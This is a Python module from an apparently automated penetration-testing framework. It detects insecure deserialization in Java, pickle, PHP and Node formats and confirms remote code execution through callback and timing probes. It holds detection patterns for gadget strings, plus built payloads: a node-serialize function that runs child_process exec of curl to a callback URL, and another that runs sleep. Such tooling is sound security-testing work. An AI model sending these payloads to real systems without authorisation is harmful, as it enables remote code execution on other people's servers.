"""Insecure deserialization detect + OAST/timing probes (N13.1).

Stage-1: passive magic-byte / format signatures → ``deserialization_signal``
(≠ Access). Stage-2 CONFIRM: OAST-backed gadget probes + timing differentials →
``deserialization_rce_proven`` / ``rce_oast_proven`` only with U1 oracle
(nonce observed or eval marker). Never silent auto-RCE.
"""

from __future__ import annotations

import base64
import binascii
import re
import time
from typing import Any, Callable, Iterable
from urllib.parse import quote

from blazar_core.oast import (
    classify_oast_proof,
    make_oast_probe,
    nonce_observed_in_text,
)

# Java ObjectInputStream magic (hex AC ED / base64 rO0).
_JAVA_B64_RE = re.compile(r"(?i)\brO0[AB][A-Za-z0-9+/=]{8,}")
_JAVA_HEX_RE = re.compile(r"(?i)\baced0005[0-9a-f]{8,}")
_JAVA_TEXT_RE = re.compile(
    r"(?i)(?:ObjectInputStream|ysoserial|java\.io\.Serializable|"
    r"InvokerTransformer|CommonsCollections)"
)

# Python pickle opcodes / reduce gadgets.
_PICKLE_BIN_RE = re.compile(rb"(?:\x80[\x02-\x05]|\x63__builtin__|\x63posix|\x63os\n)")
_PICKLE_TEXT_RE = re.compile(
    r"(?i)(?:__reduce__|cposix\nsystem|c__builtin__\neval|"
    r"pickle\.loads|cloudpickle|marshal\.loads)"
)

# PHP serialize().
_PHP_SERIAL_RE = re.compile(
    r"(?:O:\d+:\"[A-Za-z0-9_\\\\]{1,80}\":\d+:\{|a:\d+:\{|C:\d+:\")"
)
_PHP_TEXT_RE = re.compile(
    r"(?i)(?:unserialize\s*\(|phpggc|Phar::|phar://|__wakeup|__destruct)"
)

# Node serialize / RCE gadgets in JSON.
# Do NOT match bare ``function(){`` — that false-positives on every JS page
# (XSS Game, SPAs) and previously ranked deserialization above XSS recipes.
# N64: also catch cheatsheet evil-function / vm-breakout tokens in evidence.
_NODE_SERIAL_RE = re.compile(
    r"(?i)(?:_\$\$ND_FUNC\$\$_|node-serialize|"
    r"require\s*\(\s*['\"]child_process['\"]|"
    r"process\.mainModule\.require|"
    r"child_process\)\.exec(?:Sync)?|"
    r"vm\.runInNewContext|"
    r"unserialize\s*\()"
)

_FIELD_HINT_RE = re.compile(
    r"(?i)\b(?:data|payload|serialized|object|pickle|viewstate|"
    r"__VIEWSTATE|state|blob|token_obj|session_obj)\b"
)

_EVAL_ORACLE_RE = re.compile(
    r"(?i)(?:\buid=\d+|\bgid=\d+|www-data|/etc/passwd|"
    r"deserialization_rce_proven|blazar_deser_eval|"
    r"rce_oast_proven)"
)

_TIMING_SLEEP_S = 2.5


def detect_serialization_format(
    blob: str | bytes,
    *,
    content_type: str = "",
) -> dict[str, Any]:
    """Passive format detect from body/cookie/param text (signal ≠ Access)."""
    formats: list[str] = []
    evidence: list[str] = []
    text = ""
    raw = b""
    if isinstance(blob, bytes):
        raw = blob
        text = blob.decode("latin-1", errors="replace")
    else:
        text = blob or ""
        raw = text.encode("latin-1", errors="replace")

    ct = (content_type or "").lower()
    if _JAVA_B64_RE.search(text) or _JAVA_HEX_RE.search(text) or _JAVA_TEXT_RE.search(text):
        formats.append("java")
        evidence.append("java_magic")
    if (
        _PICKLE_BIN_RE.search(raw)
        or _PICKLE_TEXT_RE.search(text)
        or "application/x-python-pickle" in ct
    ):
        formats.append("python")
        evidence.append("pickle")
    if _PHP_SERIAL_RE.search(text) or _PHP_TEXT_RE.search(text):
        formats.append("php")
        evidence.append("php_serialize")
    if _NODE_SERIAL_RE.search(text):
        formats.append("node")
        evidence.append("node_serialize")

    # Base64 wrapper that decodes to Java/pickle magic.
    for m in re.finditer(r"(?i)\b([A-Za-z0-9+/]{24,}={0,2})\b", text):
        try:
            decoded = base64.b64decode(m.group(1) + "==", validate=False)
        except (binascii.Error, ValueError):
            continue
        if decoded.startswith(b"\xac\xed\x00\x05"):
            if "java" not in formats:
                formats.append("java")
                evidence.append("java_b64_decoded")
        if decoded[:2] in {b"\x80\x02", b"\x80\x03", b"\x80\x04", b"\x80\x05"}:
            if "python" not in formats:
                formats.append("python")
                evidence.append("pickle_b64_decoded")

    field_hint = bool(_FIELD_HINT_RE.search(text))
    detected = bool(formats)
    return {
        "detected": detected,
        "formats": formats,
        "evidence": evidence,
        "field_hint": field_hint,
        "tag": "deserialization_signal" if detected else "",
        "signal_only": True,
        "note": (
            f"deserialization_signal formats={','.join(formats) or 'none'} "
            f"evidence={','.join(evidence) or 'n/a'} (signal≠Access)"
            if detected
            else ""
        ),
    }


def stamp_deserialization_signal(
    state: Any,
    *,
    blob: str | bytes = "",
    content_type: str = "",
    source: str = "deserialization",
    upsert_finding_fn: Callable[..., Any] | None = None,
) -> dict[str, Any]:
    """Stamp ``deserialization_signal`` — never ``access_proof``."""
    verdict = detect_serialization_format(blob, content_type=content_type)
    if not verdict.get("detected"):
        return verdict
    if upsert_finding_fn is None:
        from blazar_core.runtime import upsert_finding as upsert_finding_fn  # type: ignore

    upsert_finding_fn(
        state,
        tag="deserialization_signal",
        source=source,
        note=str(verdict["note"])[:360],
    )
    return verdict


def build_deser_oast_payload(
    fmt: str,
    *,
    oast_url: str,
    nonce: str = "",
) -> dict[str, str]:
    """Build a safe probe payload embedding OAST URL (CONFIRM path).

    Payloads are canaries / hypothesis shapes — Access still needs OAST/eval
    oracle. Never claims RCE from echo alone.
    """
    fmt_l = (fmt or "java").strip().lower()
    marker = nonce or "blazar_deser"
    url = oast_url or f"http://oast.invalid/rce/{marker}"
    if fmt_l == "php":
        # Harmless serialized string carrying OAST URL as canary data.
        # Include rce_oast / __reduce__ needles so sink fingerprints match.
        payload = (
            f'O:8:"stdClass":1:{{s:3:"url";s:{len(url)}:"{url}";}}'
            f";rce_oast={marker};__reduce__"
        )
        return {"format": "php", "payload": payload, "content_type": "application/x-php-serialized"}
    if fmt_l == "python":
        # Text pickle canary — still needs oracle. Label with sink needles.
        payload = f"pickle __reduce__ rce_oast={url} nonce={marker}"
        return {"format": "python", "payload": payload, "content_type": "application/x-python-pickle"}
    if fmt_l == "node":
        # N64: node-serialize + cheatsheet child_process shapes (OAST canary only).
        payload = (
            '{"rce":"_$$ND_FUNC$$_function(){'
            f"require('child_process').exec('curl {url}');"
            f'}}()","rce_oast":"{marker}","__reduce__":true}}'
        )
        return {"format": "node", "payload": payload, "content_type": "application/json"}
    # Java-ish base64 canary (not a full ysoserial blob — OAST proves impact).
    inner = f"ysoserial java.lang.Runtime rce_oast={url} nonce={marker}".encode("utf-8")
    b64 = base64.b64encode(b"\xac\xed\x00\x05" + inner).decode("ascii")
    # Plaintext twin for sinks that match before base64 decode.
    return {
        "format": "java",
        "payload": f"ysoserial java.lang.Runtime rce_oast={url} {b64}",
        "content_type": "application/java-serialized-object",
    }


def build_timing_payload(fmt: str, *, sleep_s: float = _TIMING_SLEEP_S) -> dict[str, str]:
    """Timing canary payload (sleep/delay) for blind deser differentials."""
    delay = max(1.0, min(float(sleep_s), 5.0))
    fmt_l = (fmt or "java").strip().lower()
    if fmt_l == "php":
        payload = f'O:8:"stdClass":1:{{s:5:"sleep";i:{int(delay)};}}'
    elif fmt_l == "python":
        payload = f"blazar_deser_sleep={delay}"
    elif fmt_l == "node":
        payload = (
            '{"rce":"_$$ND_FUNC$$_function(){'
            f"require('child_process').execSync('sleep {int(delay)}');"
            '}()"}'
        )
    else:
        payload = base64.b64encode(
            f"blazar_deser_sleep={delay}".encode("utf-8")
        ).decode("ascii")
    return {"format": fmt_l, "payload": payload, "sleep_s": str(delay)}


def classify_deser_timing(
    *,
    baseline_s: float,
    probe_s: float,
    sleep_s: float = _TIMING_SLEEP_S,
) -> dict[str, Any]:
    """Timing differential → signal only (never Access without OAST/eval)."""
    delta = float(probe_s) - float(baseline_s)
    threshold = max(1.0, float(sleep_s) * 0.6)
    hit = delta >= threshold
    return {
        "ok": hit,
        "proven": False,  # timing alone ≠ Access
        "tag": "deserialization_signal" if hit else "",
        "delta_s": round(delta, 3),
        "reason": (
            f"deserialization_signal timing_delta={delta:.2f}s "
            f"(sleep≈{sleep_s}s; timing≠Access until OAST/eval)"
            if hit
            else f"no timing differential (delta={delta:.2f}s)"
        ),
    }


def classify_deser_proof(
    *,
    poll_blob: str = "",
    nonce: str = "",
    response_body: str = "",
    format_name: str = "",
) -> dict[str, Any]:
    """Access-grade proof: OAST nonce observed or in-band eval oracle."""
    out: dict[str, Any] = {
        "ok": False,
        "proven": False,
        "tag": "",
        "reason": "",
    }
    oast = classify_oast_proof("rce", nonce, poll_blob) if nonce else {"ok": False}
    if oast.get("ok"):
        out["ok"] = True
        out["proven"] = True
        out["tag"] = "rce_oast_proven"
        out["reason"] = (
            f"rce_oast_proven deserialization OAST nonce {nonce} observed "
            f"(format={format_name or 'unknown'})"
        )
        return out

    body = response_body or ""
    if nonce and nonce_observed_in_text(nonce, body) and _EVAL_ORACLE_RE.search(body):
        out["ok"] = True
        out["proven"] = True
        out["tag"] = "deserialization_rce_proven"
        out["reason"] = (
            f"deserialization_rce_proven eval oracle + nonce {nonce} "
            f"(format={format_name or 'unknown'})"
        )
        return out
    if _EVAL_ORACLE_RE.search(body) and re.search(
        r"(?i)(?:uid=\d+|blazar_deser_eval|deserialization_rce_proven)", body
    ):
        out["ok"] = True
        out["proven"] = True
        out["tag"] = "deserialization_rce_proven"
        out["reason"] = (
            f"deserialization_rce_proven eval oracle "
            f"(format={format_name or 'unknown'})"
        )
        return out

    out["reason"] = (
        "deserialization_signal only — no OAST nonce / eval oracle "
        "(signature≠Access)"
    )
    return out


def stamp_deser_result(
    state: Any,
    proof: dict[str, Any],
    *,
    source: str = "deserialization",
    upsert_finding_fn: Callable[..., Any] | None = None,
    record_access_proof_fn: Callable[..., Any] | None = None,
) -> dict[str, Any]:
    """Stamp proven deser RCE + U1 Access, or signal-only."""
    if upsert_finding_fn is None:
        from blazar_core.runtime import upsert_finding as upsert_finding_fn  # type: ignore
    if record_access_proof_fn is None:
        from blazar_core.access_oracle import record_access_proof as record_access_proof_fn  # type: ignore

    if not proof.get("proven"):
        note = str(proof.get("reason") or "deserialization probe — no oracle")[:360]
        upsert_finding_fn(
            state,
            tag="deserialization_signal",
            source=source,
            note=note,
        )
        return {"ok": False, "tag": "deserialization_signal", "note": note}

    note = str(proof.get("reason") or "")[:400]
    tag = str(proof.get("tag") or "deserialization_rce_proven")
    upsert_finding_fn(state, tag=tag, source=source, note=note)
    if tag == "rce_oast_proven":
        upsert_finding_fn(state, tag="deserialization_rce_proven", source=source, note=note)
    record_access_proof_fn(state, source=source, note=note)
    return {"ok": True, "tag": tag, "note": note}


def make_deser_oast_probe(
    *,
    base: str | None = None,
    environ: dict[str, str] | None = None,
) -> Any:
    """Allocate N10 OAST probe for deser RCE callback."""
    return make_oast_probe("rce", base=base, environ=environ, note="deserialization")


def harvest_deser_from_texts(texts: Iterable[str]) -> dict[str, Any]:
    """Merge detect across Stage-1 body/cookie/param texts."""
    merged: dict[str, Any] = {
        "detected": False,
        "formats": [],
        "evidence": [],
        "tag": "",
        "note": "",
        "signal_only": True,
    }
    formats: list[str] = []
    evidence: list[str] = []
    for text in texts:
        hit = detect_serialization_format(text or "")
        if not hit.get("detected"):
            continue
        merged["detected"] = True
        for f in hit.get("formats") or []:
            if f not in formats:
                formats.append(f)
        for e in hit.get("evidence") or []:
            if e not in evidence:
                evidence.append(e)
    merged["formats"] = formats
    merged["evidence"] = evidence
    if formats:
        merged["tag"] = "deserialization_signal"
        merged["note"] = (
            f"deserialization_signal formats={','.join(formats)} "
            f"evidence={','.join(evidence)} (signal≠Access)"
        )
    return merged


def probe_url_with_payload(url: str, payload: str, *, param: str = "data") -> str:
    """Append serialized canary as query param (SCOPE helper)."""
    sep = "&" if "?" in url else "?"
    return f"{url}{sep}{param}={quote(payload, safe='')}"


def timed_request(
    request_fn: Callable[[], tuple[int, str]],
) -> tuple[int, str, float]:
    """Run ``request_fn`` and return (status, body, elapsed_s)."""
    t0 = time.perf_counter()
    status, body = request_fn()
    return status, body, time.perf_counter() - t0


__all__ = [
    "build_deser_oast_payload",
    "build_timing_payload",
    "classify_deser_proof",
    "classify_deser_timing",
    "detect_serialization_format",
    "harvest_deser_from_texts",
    "make_deser_oast_probe",
    "probe_url_with_payload",
    "stamp_deserialization_signal",
    "stamp_deser_result",
    "timed_request",
]
